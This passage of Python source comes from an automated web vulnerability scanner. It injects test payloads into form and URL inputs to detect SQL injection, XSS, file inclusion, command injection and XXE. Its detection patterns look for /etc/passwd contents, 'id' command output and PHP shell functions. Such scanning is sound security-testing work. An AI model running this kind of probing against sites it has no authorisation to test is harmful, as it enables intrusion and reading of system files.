                "quoted string not properly terminated", "unclosed quotation mark"
            ]

            # Medium confidence patterns
            medium_confidence_errors = [
                "mysql", "oracle", "postgresql", "sqlite", "database error",
                "invalid query", "sql command not properly ended"
            ]

            if any(error in content for error in high_confidence_errors):
                confidence_score += 80
            elif any(error in content for error in medium_confidence_errors):
                confidence_score += 50

            # Additional factors
            if status_code == 500:  # Internal server error often indicates SQL error
                confidence_score += 20
            if "warning" in content and "mysql" in content:
                confidence_score += 30

        elif injection_type == "time_based":
            # Time-based confidence calculation
            if response_time > 5.0:
                confidence_score += 90
            elif response_time > 4.0:
                confidence_score += 70
            elif response_time > 3.0:
                confidence_score += 50
            else:
                confidence_score += 20

            # Consistency check - multiple time delays increase confidence
            if hasattr(self, '_time_delays') and len(self._time_delays) > 1:
                avg_delay = sum(self._time_delays) / len(self._time_delays)
                if avg_delay > 3.0:
                    confidence_score += 20

        elif injection_type == "union_based":
            # Union-based confidence patterns
            high_confidence_union = [
                "user()", "database()", "version()", "@@version", "current_user",
                "information_schema", "table_schema", "table_name", "column_name"
            ]

            medium_confidence_union = [
                "mysql", "root@", "localhost", "null,null", "concat(", "group_concat("
            ]

            union_matches = sum(1 for pattern in high_confidence_union if pattern in content)
            if union_matches >= 2:
                confidence_score += 85
            elif union_matches >= 1:
                confidence_score += 60
            elif any(pattern in content for pattern in medium_confidence_union):
                confidence_score += 40

        elif injection_type == "boolean_based":
            # Boolean-based confidence calculation
            if status_code == 200:
                confidence_score += 30

            # Check for typical boolean responses
            boolean_indicators = ["true", "false", "1=1", "1=0", "admin", "login", "welcome"]
            if any(indicator in content for indicator in boolean_indicators):
                confidence_score += 40

            # Content length analysis
            if content_length > 1000:  # Substantial content suggests valid response
                confidence_score += 20

        # Convert score to confidence level
        if confidence_score >= 80:
            return "Very High"
        elif confidence_score >= 60:
            return "High"
        elif confidence_score >= 40:
            return "Medium"
        elif confidence_score >= 20:
            return "Low"
        else:
            return "Very Low"

    async def _test_xss_vulnerabilities(self, inputs: List[Dict[str, Any]], show_progress: bool):
        """
        Test for XSS vulnerabilities.

        Args:
            inputs: List of input points to test
            show_progress: Whether to show progress
        """
        if not inputs:
            return

        self.logger.info(f"Testing {len(inputs)} inputs for XSS")

        if show_progress:
            with Progress(
                SpinnerColumn(),
                TextColumn("[progress.description]{task.description}"),
                BarColumn(),
                TextColumn("[progress.percentage]{task.percentage:>3.0f}%"),
                TimeElapsedColumn(),
                refresh_per_second=4,
                transient=True
            ) as progress:
                task = progress.add_task("Testing XSS...", total=len(inputs))

                for input_data in inputs:
                    await self._test_input_xss(input_data)
                    progress.update(task, advance=1)

                    if self.delay_between_tests > 0:
                        await asyncio.sleep(self.delay_between_tests)
        else:
            for input_data in inputs:
                await self._test_input_xss(input_data)
                if self.delay_between_tests > 0:
                    await asyncio.sleep(self.delay_between_tests)

    async def _test_input_xss(self, input_data: Dict[str, Any]):
        """
        Test a single input for XSS vulnerabilities.

        Args:
            input_data: Input data dictionary
        """
        input_name = input_data.get("name", "")
        if not input_name:
            return

        # Test different XSS types
        for xss_type, payloads in self.xss_payloads.items():
            for payload in payloads[:self.max_payloads_per_test]:
                try:
                    vulnerability = await self._test_xss_payload(input_data, payload, xss_type)
                    if vulnerability:
                        self.discovered_vulnerabilities.append(vulnerability)
                        self.stats["xss"] += 1
                        self.stats["vulnerabilities_found"] += 1

                        self.logger.debug(f"XSS found: {vulnerability['type']} in {input_name}")
                        break

                except Exception as e:
                    self.logger.debug(f"Error testing XSS payload on {input_name}: {e}")
                    self.stats["test_errors"] += 1

                self.stats["total_tests"] += 1

    async def _test_xss_payload(self, input_data: Dict[str, Any], payload: str,
                               xss_type: str) -> Optional[Dict[str, Any]]:
        """
        Test a specific XSS payload.

        Args:
            input_data: Input data dictionary
            payload: XSS payload
            xss_type: Type of XSS (basic, encoded, filter_bypass, dom_based)

        Returns:
            Vulnerability data if found, None otherwise
        """
        try:
            # Prepare the test request
            test_data = await self._prepare_test_request(input_data, payload)
            if not test_data:
                return None

            # Send the test request
            response = await self.http_client.request(
                method=test_data["method"],
                url=test_data["url"],
                data=test_data.get("data"),
                params=test_data.get("params"),
                timeout=self.test_timeout
            )

            # Analyze response for XSS indicators
            if self._analyze_xss_response(response, payload, xss_type):
                return {
                    "type": f"Cross-Site Scripting ({xss_type})",
                    "severity": "High",
                    "input_name": input_data.get("name"),
                    "input_type": input_data.get("type"),
                    "payload": payload,
                    "url": test_data["url"],
                    "method": test_data["method"],
                    "parameter": input_data.get("name"),
                    "evidence": self._extract_xss_evidence(response, payload),
                    "status_code": response.get("status_code"),
                    "confidence": self._calculate_xss_confidence(response, payload, xss_type),
                    "impact": "Session hijacking, credential theft, malicious redirects",
                    "recommendation": "Implement proper input validation and output encoding"
                }

        except Exception as e:
            self.logger.debug(f"Error in XSS payload test: {e}")

        return None

    def _analyze_xss_response(self, response: Dict[str, Any], payload: str, xss_type: str) -> bool:
        """
        Analyze response for XSS indicators with enhanced precision.

        Args:
            response: HTTP response data
            payload: XSS payload used
            xss_type: Type of XSS tested

        Returns:
            True if XSS detected
        """
        content = response.get("content", "")
        status_code = response.get("status_code", 0)

        if status_code != 200:
            return False

        content_lower = content.lower()
        payload_lower = payload.lower()

        # Enhanced XSS detection logic - Much more precise
        if xss_type == "basic":
            # Step 1: Check if payload is reflected
            if payload_lower not in content_lower:
                return False

            # Step 2: Verify it's in a dangerous context and not escaped
            return self._verify_xss_execution_context(content, payload, "basic")

        elif xss_type == "encoded":
            # Check for encoded payloads that got decoded and executed
            try:
                # URL decode
                decoded_payload = urllib.parse.unquote(payload)
                if decoded_payload.lower() in content_lower:
                    if self._verify_xss_execution_context(content, decoded_payload, "encoded"):
                        return True

                # HTML entity decode
                import html
                html_decoded = html.unescape(payload)
                if html_decoded.lower() in content_lower:
                    if self._verify_xss_execution_context(content, html_decoded, "encoded"):
                        return True
            except:
                pass

        elif xss_type == "filter_bypass":
            # Check for bypass techniques - More precise
            if payload_lower not in content_lower:
                return False

            # Verify the bypass was successful and payload can execute
            return self._verify_xss_execution_context(content, payload, "filter_bypass")

        elif xss_type == "dom_based":
            # DOM-based XSS detection - Check for actual DOM manipulation
            dom_execution_patterns = [
                "javascript:", "data:text/html", "data:text/javascript",
                "vbscript:", "eval(", "settimeout(", "setinterval(",
                "document.write", "innerhtml", "outerhtml"
            ]

            # Check if payload appears in DOM manipulation context
            for pattern in dom_execution_patterns:
                if pattern in content_lower and payload_lower in content_lower:
                    # Verify it's in executable context
                    if self._verify_dom_xss_context(content, payload, pattern):
                        return True

        return False

    def _verify_xss_execution_context(self, content: str, payload: str, xss_type: str) -> bool:
        """
        Verify if XSS payload is in an executable context.

        Args:
            content: Response content
            payload: XSS payload
            xss_type: Type of XSS

        Returns:
            True if payload is in executable context
        """
        content_lower = content.lower()
        payload_lower = payload.lower()

        # Find payload position in content
        payload_index = content_lower.find(payload_lower)
        if payload_index == -1:
            return False

        # Get context around payload (100 chars before and after)
        start = max(0, payload_index - 100)
        end = min(len(content), payload_index + len(payload) + 100)
        context = content[start:end].lower()

        # Check for dangerous execution contexts
        dangerous_contexts = [
            # Script tag contexts
            "<script>" in context and "</script>" in context,
            # Event handler contexts
            any(f"on{event}=" in context for event in ["click", "load", "error", "focus", "mouseover"]),
            # JavaScript URL contexts
            "javascript:" in context,
            # Data URL contexts
            "data:text/html" in context,
            # Attribute contexts that can execute JS
            any(attr in context for attr in ["href=", "src=", "action="]) and "javascript:" in context
        ]

        # Additional checks for specific XSS types
        if xss_type == "basic":
            # For basic XSS, require clear script execution indicators
            script_indicators = [
                "<script>" in context and "alert" in context,
                "onerror=" in context and "alert" in context,
                "onload=" in context and "alert" in context
            ]
            return any(dangerous_contexts) and any(script_indicators)

        elif xss_type == "filter_bypass":
            # For filter bypass, check if bypass techniques are present
            bypass_indicators = [
                "script" in payload_lower and "<script>" in context,
                "img" in payload_lower and "onerror=" in context,
                "svg" in payload_lower and "onload=" in context
            ]
            return any(dangerous_contexts) and any(bypass_indicators)

        elif xss_type == "encoded":
            # For encoded XSS, verify decoding occurred
            return any(dangerous_contexts)

        return any(dangerous_contexts)

    def _verify_dom_xss_context(self, content: str, payload: str, pattern: str) -> bool:
        """
        Verify DOM-based XSS execution context.

        Args:
            content: Response content
            payload: XSS payload
            pattern: DOM pattern found

        Returns:
            True if DOM XSS is possible
        """
        content_lower = content.lower()
        payload_lower = payload.lower()

        # Check if payload appears near DOM manipulation functions
        pattern_index = content_lower.find(pattern)
        payload_index = content_lower.find(payload_lower)

        if pattern_index == -1 or payload_index == -1:
            return False

        # Check if payload is within 200 characters of DOM pattern
        distance = abs(pattern_index - payload_index)
        if distance > 200:
            return False

        # Additional DOM XSS indicators
        dom_xss_indicators = [
            "document.write" in content_lower,
            "innerhtml" in content_lower,
            "eval(" in content_lower,
            "settimeout(" in content_lower
        ]

        return any(dom_xss_indicators)

    def _is_dangerous_xss_context(self, content: str, payload: str) -> bool:
        """
        Check if XSS payload is in a dangerous context.

        Args:
            content: Response content
            payload: XSS payload

        Returns:
            True if in dangerous context
        """
        # Look for payload in dangerous HTML contexts
        dangerous_contexts = [
            f'<script>{payload}</script>',
            f'<script>{payload}',
            f'{payload}</script>',
            f'onerror={payload}',
            f'onload={payload}',
            f'href="javascript:{payload}"',
            f'src="javascript:{payload}"'
        ]

        content_lower = content.lower()
        payload_lower = payload.lower()

        for context in dangerous_contexts:
            if context.lower() in content_lower:
                return True

        # Check if payload contains script tags and they're not encoded
        if '<script>' in payload_lower and '&lt;script&gt;' not in content_lower:
            if payload_lower in content_lower:
                return True

        return False

    def _extract_xss_evidence(self, response: Dict[str, Any], payload: str) -> str:
        """Extract evidence of XSS from response."""
        content = response.get("content", "")

        # Find the context where payload appears
        payload_index = content.lower().find(payload.lower())
        if payload_index != -1:
            start = max(0, payload_index - 50)
            end = min(len(content), payload_index + len(payload) + 50)
            return content[start:end]

        return f"XSS payload reflected in response"

    def _calculate_xss_confidence(self, response: Dict[str, Any], payload: str, xss_type: str) -> str:
        """Calculate confidence level for XSS detection with enhanced accuracy."""
        content = response.get("content", "")
        content_lower = content.lower()
        payload_lower = payload.lower()
        status_code = response.get("status_code", 0)

        confidence_score = 0

        # Base reflection check
        if payload in content:  # Exact payload reflection
            confidence_score += 60
        elif payload_lower in content_lower:  # Case-insensitive reflection
            confidence_score += 40

        # XSS type specific checks
        if xss_type == "basic":
            # Check for dangerous tags and attributes
            dangerous_patterns = [
                "<script>", "</script>", "javascript:", "onerror=", "onload=",
                "onclick=", "onmouseover=", "onfocus=", "alert(", "eval("
            ]

            pattern_matches = sum(1 for pattern in dangerous_patterns if pattern in content_lower)
            confidence_score += pattern_matches * 15

            # High confidence if script tags are unescaped
            if "<script>" in content_lower and "alert" in content_lower:
                confidence_score += 40

        elif xss_type == "encoded":
            # Check if encoded payload got decoded and executed
            import urllib.parse
            import html

            try:
                decoded_url = urllib.parse.unquote(payload)
                decoded_html = html.unescape(payload)

                if decoded_url in content or decoded_html in content:
                    confidence_score += 50
            except:
                pass

        elif xss_type == "filter_bypass":
            # Check for successful filter bypass indicators
            bypass_indicators = [
                "script", "img", "svg", "iframe", "object", "embed",
                "javascript:", "data:", "vbscript:", "alert", "eval"
            ]

            bypass_matches = sum(1 for indicator in bypass_indicators if indicator in content_lower)
            if bypass_matches >= 3:
                confidence_score += 50
            elif bypass_matches >= 2:
                confidence_score += 30

        elif xss_type == "dom_based":
            # DOM-based XSS indicators
            dom_indicators = [
                "javascript:", "data:text/html", "eval(", "settimeout(",
                "setinterval(", "function(", "document.write"
            ]

            if any(indicator in content_lower for indicator in dom_indicators):
                confidence_score += 45

        # Additional confidence factors
        if status_code == 200:
            confidence_score += 10

        # Check for XSS context (inside HTML tags, attributes, etc.)
        if self._analyze_xss_context(content, payload):
            confidence_score += 25

        # Penalty for common false positive patterns
        false_positive_patterns = [
            "error", "invalid", "forbidden", "not found", "access denied"
        ]

        if any(pattern in content_lower for pattern in false_positive_patterns):
            confidence_score -= 20

        # Convert score to confidence level
        if confidence_score >= 90:
            return "Very High"
        elif confidence_score >= 70:
            return "High"
        elif confidence_score >= 50:
            return "Medium"
        elif confidence_score >= 30:
            return "Low"
        else:
            return "Very Low"

    def _analyze_xss_context(self, content: str, payload: str) -> bool:
        """Analyze if XSS payload is in a dangerous context."""
        try:
            from bs4 import BeautifulSoup
            soup = BeautifulSoup(content, 'html.parser')

            # Check if payload appears in dangerous contexts
            dangerous_contexts = [
                'script', 'style', 'iframe', 'object', 'embed'
            ]

            for tag_name in dangerous_contexts:
                tags = soup.find_all(tag_name)
                for tag in tags:
                    if tag.string and payload in tag.string:
                        return True

            # Check for payload in event handlers
            for tag in soup.find_all():
                for attr_name, attr_value in tag.attrs.items():
                    if attr_name.startswith('on') and isinstance(attr_value, str):
                        if payload in attr_value:
                            return True

            return False
        except:
            # Fallback to simple string matching
            dangerous_contexts = [
                f'<script>{payload}', f'onerror="{payload}"', f'onclick="{payload}"',
                f'javascript:{payload}', f'data:text/html,{payload}'
            ]

            return any(context in content for context in dangerous_contexts)

    async def _test_file_inclusion(self, inputs: List[Dict[str, Any]], show_progress: bool):
        """
        Test for file inclusion vulnerabilities.

        Args:
            inputs: List of input points to test
            show_progress: Whether to show progress
        """
        if not inputs:
            return

        self.logger.info(f"Testing {len(inputs)} inputs for file inclusion")

        # Filter inputs that might be vulnerable to file inclusion
        file_inputs = [inp for inp in inputs if self._is_file_inclusion_candidate(inp)]

        if not file_inputs:
            return

        if show_progress:
            with Progress(
                SpinnerColumn(),
                TextColumn("[progress.description]{task.description}"),
                BarColumn(),
                TextColumn("[progress.percentage]{task.percentage:>3.0f}%"),
                TimeElapsedColumn(),
                refresh_per_second=4,
                transient=True
            ) as progress:
                task = progress.add_task("Testing file inclusion...", total=len(file_inputs))

                for input_data in file_inputs:
                    await self._test_input_file_inclusion(input_data)
                    progress.update(task, advance=1)

                    if self.delay_between_tests > 0:
                        await asyncio.sleep(self.delay_between_tests)
        else:
            for input_data in file_inputs:
                await self._test_input_file_inclusion(input_data)
                if self.delay_between_tests > 0:
                    await asyncio.sleep(self.delay_between_tests)

    def _is_file_inclusion_candidate(self, input_data: Dict[str, Any]) -> bool:
        """Check if input is a candidate for file inclusion testing."""
        name = input_data.get("name", "").lower()
        classification = input_data.get("testing_classification", "")

        # Look for file-related parameter names
        file_indicators = ["file", "path", "dir", "page", "include", "require",
                          "template", "view", "document", "load", "read"]

        return (any(indicator in name for indicator in file_indicators) or
                classification in ["file_path", "url"])

    async def _test_input_file_inclusion(self, input_data: Dict[str, Any]):
        """
        Test a single input for file inclusion vulnerabilities.

        Args:
            input_data: Input data dictionary
        """
        input_name = input_data.get("name", "")

        # Test different file inclusion types
        for inclusion_type, payloads in self.file_inclusion_payloads.items():
            for payload in payloads[:self.max_payloads_per_test]:
                try:
                    vulnerability = await self._test_file_inclusion_payload(
                        input_data, payload, inclusion_type)
                    if vulnerability:
                        self.discovered_vulnerabilities.append(vulnerability)
                        self.stats["file_inclusion"] += 1
                        self.stats["vulnerabilities_found"] += 1

                        self.logger.debug(f"File inclusion found: {vulnerability['type']} in {input_name}")
                        break

                except Exception as e:
                    self.logger.debug(f"Error testing file inclusion payload on {input_name}: {e}")
                    self.stats["test_errors"] += 1

                self.stats["total_tests"] += 1

    async def _test_file_inclusion_payload(self, input_data: Dict[str, Any], payload: str,
                                         inclusion_type: str) -> Optional[Dict[str, Any]]:
        """
        Test a specific file inclusion payload.

        Args:
            input_data: Input data dictionary
            payload: File inclusion payload
            inclusion_type: Type of inclusion (lfi_linux, lfi_windows, rfi)

        Returns:
            Vulnerability data if found, None otherwise
        """
        try:
            # Prepare the test request
            test_data = await self._prepare_test_request(input_data, payload)
            if not test_data:
                return None

            # Send the test request
            response = await self.http_client.request(
                method=test_data["method"],
                url=test_data["url"],
                data=test_data.get("data"),
                params=test_data.get("params"),
                timeout=self.test_timeout
            )

            # Analyze response for file inclusion indicators
            if self._analyze_file_inclusion_response(response, payload, inclusion_type):
                vuln_type = "Local File Inclusion" if inclusion_type.startswith("lfi") else "Remote File Inclusion"

                return {
                    "type": vuln_type,
                    "severity": "High",
                    "input_name": input_data.get("name"),
                    "input_type": input_data.get("type"),
                    "payload": payload,
                    "url": test_data["url"],
                    "method": test_data["method"],
                    "parameter": input_data.get("name"),
                    "evidence": self._extract_file_inclusion_evidence(response, inclusion_type),
                    "status_code": response.get("status_code"),
                    "confidence": self._calculate_file_inclusion_confidence(response, inclusion_type),
                    "impact": "File system access, information disclosure, potential code execution",
                    "recommendation": "Validate and sanitize file paths, use whitelist approach"
                }

        except Exception as e:
            self.logger.debug(f"Error in file inclusion payload test: {e}")

        return None

    def _analyze_file_inclusion_response(self, response: Dict[str, Any], payload: str,
                                       inclusion_type: str) -> bool:
        """
        Analyze response for file inclusion indicators.

        Args:
            response: HTTP response data
            payload: File inclusion payload used
            inclusion_type: Type of inclusion tested

        Returns:
            True if file inclusion detected
        """
        content = response.get("content", "").lower()
        status_code = response.get("status_code", 0)

        if status_code != 200:
            return False

        if inclusion_type.startswith("lfi_linux"):
            # Look for Linux system file contents
            linux_indicators = [
                "root:x:0:0:root:/root:",  # /etc/passwd
                "daemon:x:1:1:daemon:",
                "bin:x:2:2:bin:",
                "localhost",  # /etc/hosts
                "127.0.0.1"
            ]
            return any(indicator in content for indicator in linux_indicators)

        elif inclusion_type.startswith("lfi_windows"):
            # Look for Windows system file contents
            windows_indicators = [
                "# copyright (c) 1993-2009 microsoft corp.",
                "127.0.0.1       localhost",
                "::1             localhost"
            ]
            return any(indicator in content for indicator in windows_indicators)

        elif inclusion_type == "rfi":
            # Look for remote file inclusion indicators
            rfi_indicators = [
                "<?php",
                "shell_exec",
                "system(",
                "eval(",
                "base64_decode"
            ]
            return any(indicator in content for indicator in rfi_indicators)

        return False

    def _extract_file_inclusion_evidence(self, response: Dict[str, Any], inclusion_type: str) -> str:
        """Extract evidence of file inclusion from response."""
        content = response.get("content", "")

        if inclusion_type.startswith("lfi_linux"):
            # Extract passwd file entries
            passwd_pattern = r"(root:x:0:0:.*?:/root:.*)"
            match = re.search(passwd_pattern, content)
            if match:
                return match.group(1)[:200]

        elif inclusion_type.startswith("lfi_windows"):
            # Extract hosts file content
            hosts_pattern = r"(127\.0\.0\.1\s+localhost)"
            match = re.search(hosts_pattern, content)
            if match:
                return match.group(1)

        return f"File inclusion successful - {inclusion_type}"

    def _calculate_file_inclusion_confidence(self, response: Dict[str, Any], inclusion_type: str) -> str:
        """Calculate confidence level for file inclusion detection."""
        content = response.get("content", "").lower()

        if inclusion_type.startswith("lfi"):
            if "root:x:0:0" in content or "127.0.0.1" in content:
                return "High"
            return "Medium"

        elif inclusion_type == "rfi":
            if "<?php" in content:
                return "High"
            return "Medium"

        return "Low"

    async def _test_command_injection(self, inputs: List[Dict[str, Any]], show_progress: bool):
        """
        Test for command injection vulnerabilities.

        Args:
            inputs: List of input points to test
            show_progress: Whether to show progress
        """
        if not inputs:
            return

        self.logger.info(f"Testing {len(inputs)} inputs for command injection")

        if show_progress:
            with Progress(
                SpinnerColumn(),
                TextColumn("[progress.description]{task.description}"),
                BarColumn(),
                TextColumn("[progress.percentage]{task.percentage:>3.0f}%"),
                TimeElapsedColumn(),
                refresh_per_second=4,
                transient=True
            ) as progress:
                task = progress.add_task("Testing command injection...", total=len(inputs))

                for input_data in inputs:
                    await self._test_input_command_injection(input_data)
                    progress.update(task, advance=1)

                    if self.delay_between_tests > 0:
                        await asyncio.sleep(self.delay_between_tests)
        else:
            for input_data in inputs:
                await self._test_input_command_injection(input_data)
                if self.delay_between_tests > 0:
                    await asyncio.sleep(self.delay_between_tests)

    async def _test_input_command_injection(self, input_data: Dict[str, Any]):
        """
        Test a single input for command injection vulnerabilities.

        Args:
            input_data: Input data dictionary
        """
        input_name = input_data.get("name", "")

        # Test both Unix and Windows command injection
        for os_type, payloads in self.command_injection_payloads.items():
            for payload in payloads[:self.max_payloads_per_test]:
                try:
                    vulnerability = await self._test_command_injection_payload(
                        input_data, payload, os_type)
                    if vulnerability:
                        self.discovered_vulnerabilities.append(vulnerability)
                        self.stats["command_injection"] += 1
                        self.stats["vulnerabilities_found"] += 1

                        self.logger.debug(f"Command injection found: {vulnerability['type']} in {input_name}")
                        break

                except Exception as e:
                    self.logger.debug(f"Error testing command injection payload on {input_name}: {e}")
                    self.stats["test_errors"] += 1

                self.stats["total_tests"] += 1

    async def _test_command_injection_payload(self, input_data: Dict[str, Any], payload: str,
                                            os_type: str) -> Optional[Dict[str, Any]]:
        """
        Test a specific command injection payload.

        Args:
            input_data: Input data dictionary
            payload: Command injection payload
            os_type: Operating system type (unix, windows)

        Returns:
            Vulnerability data if found, None otherwise
        """
        try:
            # Prepare the test request
            test_data = await self._prepare_test_request(input_data, payload)
            if not test_data:
                return None

            # Send the test request
            start_time = time.time()
            response = await self.http_client.request(
                method=test_data["method"],
                url=test_data["url"],
                data=test_data.get("data"),
                params=test_data.get("params"),
                timeout=self.test_timeout
            )
            response_time = time.time() - start_time

            # Analyze response for command injection indicators
            if self._analyze_command_injection_response(response, payload, os_type, response_time):
                return {
                    "type": f"Command Injection ({os_type})",
                    "severity": "Critical",
                    "input_name": input_data.get("name"),
                    "input_type": input_data.get("type"),
                    "payload": payload,
                    "url": test_data["url"],
                    "method": test_data["method"],
                    "parameter": input_data.get("name"),
                    "evidence": self._extract_command_injection_evidence(response, os_type),
                    "response_time": response_time,
                    "status_code": response.get("status_code"),
                    "confidence": self._calculate_command_injection_confidence(response, os_type),
                    "impact": "Remote code execution, system compromise, data theft",
                    "recommendation": "Avoid system calls, use parameterized commands, input validation"
                }

        except asyncio.TimeoutError:
            # Timeout might indicate sleep command execution
            if "sleep" in payload.lower():
                return {
                    "type": f"Command Injection ({os_type}) - Time-based",
                    "severity": "Critical",
                    "input_name": input_data.get("name"),
                    "payload": payload,
                    "url": test_data["url"],
                    "evidence": "Request timeout indicates command execution",
                    "confidence": "Medium",
                    "impact": "Remote code execution through time-based injection",
                    "recommendation": "Avoid system calls, use parameterized commands"
                }
        except Exception as e:
            self.logger.debug(f"Error in command injection payload test: {e}")

        return None

    def _analyze_command_injection_response(self, response: Dict[str, Any], payload: str,
                                          os_type: str, response_time: float) -> bool:
        """
        Analyze response for command injection indicators.

        Args:
            response: HTTP response data
            payload: Command injection payload used
            os_type: Operating system type
            response_time: Response time in seconds

        Returns:
            True if command injection detected
        """
        content = response.get("content", "").lower()
        status_code = response.get("status_code", 0)

        if status_code != 200:
            return False

        if os_type == "unix":
            # Look for Unix command output
            unix_indicators = [
                "uid=", "gid=", "groups=",  # id command
                "root:x:0:0:",  # passwd file
                "total ", "drwx",  # ls command
                "/bin/", "/usr/", "/etc/"  # directory listings
            ]

            if any(indicator in content for indicator in unix_indicators):
                return True

            # Check for sleep command (time-based)
            if "sleep" in payload.lower() and response_time > 4.0:
                return True

        elif os_type == "windows":
            # Look for Windows command output
            windows_indicators = [
                "volume in drive",  # dir command
                "directory of",
                "c:\\windows", "c:\\users",
                "<dir>", "file(s)",
                "127.0.0.1"  # ping command
            ]

            if any(indicator in content for indicator in windows_indicators):
                return True

            # Check for ping command (time-based)
            if "ping" in payload.lower() and response_time > 4.0:
                return True

        return False

    def _extract_command_injection_evidence(self, response: Dict[str, Any], os_type: str) -> str:
        """Extract evidence of command injection from response."""
        content = response.get("content", "")

        if os_type == "unix":
            # Extract id command output
            id_pattern = r"(uid=\d+.*?gid=\d+.*?groups=.*)"
            match = re.search(id_pattern, content)
            if match:
                return match.group(1)[:200]

            # Extract directory listing
            ls_pattern = r"(total \d+.*)"
            match = re.search(ls_pattern, content)
            if match:
                return match.group(1)[:200]

        elif os_type == "windows":
            # Extract directory listing
            dir_pattern = r"(Directory of.*)"
            match = re.search(dir_pattern, content, re.IGNORECASE)
            if match:
                return match.group(1)[:200]

        return f"Command injection successful - {os_type}"

    def _calculate_command_injection_confidence(self, response: Dict[str, Any], os_type: str) -> str:
        """Calculate confidence level for command injection detection."""
        content = response.get("content", "").lower()

        if os_type == "unix":
            if "uid=" in content and "gid=" in content:
                return "High"
            elif any(indicator in content for indicator in ["/bin/", "/usr/", "root:x:"]):
                return "High"
            return "Medium"

        elif os_type == "windows":
            if "directory of" in content or "volume in drive" in content:
                return "High"
            return "Medium"

        return "Low"

    async def _prepare_test_request(self, input_data: Dict[str, Any], payload: str) -> Optional[Dict[str, Any]]:
        """
        Prepare a test request for vulnerability testing.

        Args:
            input_data: Input data dictionary
            payload: Payload to inject

        Returns:
            Test request data or None if preparation failed
        """
        try:
            input_name = input_data.get("name", "")
            if not input_name:
                return None

            # Determine request method and URL
            if input_data.get("source") == "form":
                # Form input - Enhanced form handling
                form_action = input_data.get("form_action", "")
                form_method = input_data.get("form_method", "GET")
                page_url = input_data.get("page_url", "")

                # If no form action, use the page URL
                if not form_action and page_url:
                    form_action = page_url
                elif not form_action:
                    return None

                # Prepare form data with all form fields
                form_data = {}

                # Get all form inputs for this form
                form_id = input_data.get("form_id")
                if form_id:
                    # Try to get other form fields (simplified approach)
                    form_data = self._get_default_form_data(input_data)

                # Set the test payload for the target input
                form_data[input_name] = payload

                if form_method.upper() == "POST":
                    return {
                        "method": "POST",
                        "url": form_action,
                        "data": form_data
                    }
                else:
                    return {
                        "method": "GET",
                        "url": form_action,
                        "params": form_data
                    }

            elif input_data.get("source") == "url":
                # URL parameter
                base_url = input_data.get("url", "")
                if not base_url:
                    return None

                # Parse existing parameters and replace/add the test parameter
                parsed_url = urlparse(base_url)
                params = parse_qs(parsed_url.query)
                params[input_name] = [payload]

                # Reconstruct URL
                new_query = "&".join([f"{k}={quote(v[0])}" for k, v in params.items()])
                test_url = f"{parsed_url.scheme}://{parsed_url.netloc}{parsed_url.path}?{new_query}"

                return {
                    "method": "GET",
                    "url": test_url
                }

            elif input_data.get("source") == "standalone":
                # Standalone input (try as GET parameter)
                page_url = input_data.get("page_url", "")
                if not page_url:
                    return None

                return {
                    "method": "GET",
                    "url": page_url,
                    "params": {input_name: payload}
                }

        except Exception as e:
            self.logger.debug(f"Error preparing test request: {e}")

        return None

    def _get_default_form_data(self, input_data: Dict[str, Any]) -> Dict[str, str]:
        """
        Get default form data for testing.

        Args:
            input_data: Input data dictionary

        Returns:
            Dictionary with default form field values
        """
        form_data = {}

        # Common form field defaults
        common_defaults = {
            'username': 'admin',
            'user': 'admin',
            'login': 'admin',
            'email': 'test@example.com',
            'password': 'password',
            'pass': 'password',
            'pwd': 'password',
            'name': 'test',
            'firstname': 'test',
            'lastname': 'user',
            'phone': '1234567890',
            'age': '25',
            'id': '1',
            'search': 'test',
            'query': 'test',
            'q': 'test',
            'message': 'test message',
            'comment': 'test comment',
            'content': 'test content',
            'title': 'test title',
            'subject': 'test subject'
        }

        # Set default values based on input name patterns
        input_name = input_data.get("name", "").lower()
        for pattern, default_value in common_defaults.items():
            if pattern in input_name:
                form_data[input_data.get("name", "")] = default_value
                break
        else:
            # Default fallback
            form_data[input_data.get("name", "")] = "test"

        return form_data

    async def _test_xxe_injection(self, inputs: List[Dict[str, Any]], show_progress: bool):
        """
        Test for XXE injection vulnerabilities.

        Args:
            inputs: List of input points to test
            show_progress: Whether to show progress
        """
        # Filter inputs that might accept XML
        xml_inputs = [inp for inp in inputs if self._is_xml_input_candidate(inp)]

        if not xml_inputs:
            return

        self.logger.info(f"Testing {len(xml_inputs)} inputs for XXE injection")

        if show_progress:
            with Progress(
                SpinnerColumn(),
                TextColumn("[progress.description]{task.description}"),
                BarColumn(),
                TextColumn("[progress.percentage]{task.percentage:>3.0f}%"),
                TimeElapsedColumn(),
                console=None
            ) as progress:
                task = progress.add_task("Testing XXE...", total=len(xml_inputs))

                for input_data in xml_inputs:
                    await self._test_input_xxe(input_data)
                    progress.update(task, advance=1)
        else:
            for input_data in xml_inputs:
                await self._test_input_xxe(input_data)

    def _is_xml_input_candidate(self, input_data: Dict[str, Any]) -> bool:
        """Check if input might accept XML data."""
        name = input_data.get("name", "").lower()
        input_type = input_data.get("type", "").lower()
        classification = input_data.get("testing_classification", "")

        # Look for XML-related indicators
        xml_indicators = ["xml", "data", "content", "body", "message"]

        return (any(indicator in name for indicator in xml_indicators) or
                input_type == "textarea" or
                classification == "text_area")

    async def _test_input_xxe(self, input_data: Dict[str, Any]):
        """Test a single input for XXE vulnerabilities."""
        for payload in self.xxe_payloads:
            try:
                vulnerability = await self._test_xxe_payload(input_data, payload)
                if vulnerability:
                    self.discovered_vulnerabilities.append(vulnerability)
                    self.stats["xxe"] += 1
                    self.stats["vulnerabilities_found"] += 1
                    break
            except Exception as e:
                self.logger.debug(f"Error testing XXE payload: {e}")
                self.stats["test_errors"] += 1

            self.stats["total_tests"] += 1

    async def _test_xxe_payload(self, input_data: Dict[str, Any], payload: str) -> Optional[Dict[str, Any]]:
        """Test a specific XXE payload."""
        try:
            test_data = await self._prepare_test_request(input_data, payload)
            if not test_data:
                return None

            # Set appropriate content type for XML
            headers = {"Content-Type": "application/xml"}

            response = await self.http_client.request(
                method=test_data["method"],
                url=test_data["url"],
                data=test_data.get("data"),
                params=test_data.get("params"),
                headers=headers,
                timeout=self.test_timeout
            )

            if self._analyze_xxe_response(response, payload):
                return {
                    "type": "XXE Injection",
                    "severity": "High",
                    "input_name": input_data.get("name"),
                    "payload": payload,
                    "url": test_data["url"],
                    "evidence": self._extract_xxe_evidence(response),
                    "confidence": "High",
                    "impact": "File disclosure, SSRF, denial of service",
                    "recommendation": "Disable external entity processing in XML parsers"
                }
        except Exception as e:
            self.logger.debug(f"Error in XXE payload test: {e}")

        return None

    def _analyze_xxe_response(self, response: Dict[str, Any], payload: str) -> bool:
        """Analyze response for XXE indicators."""
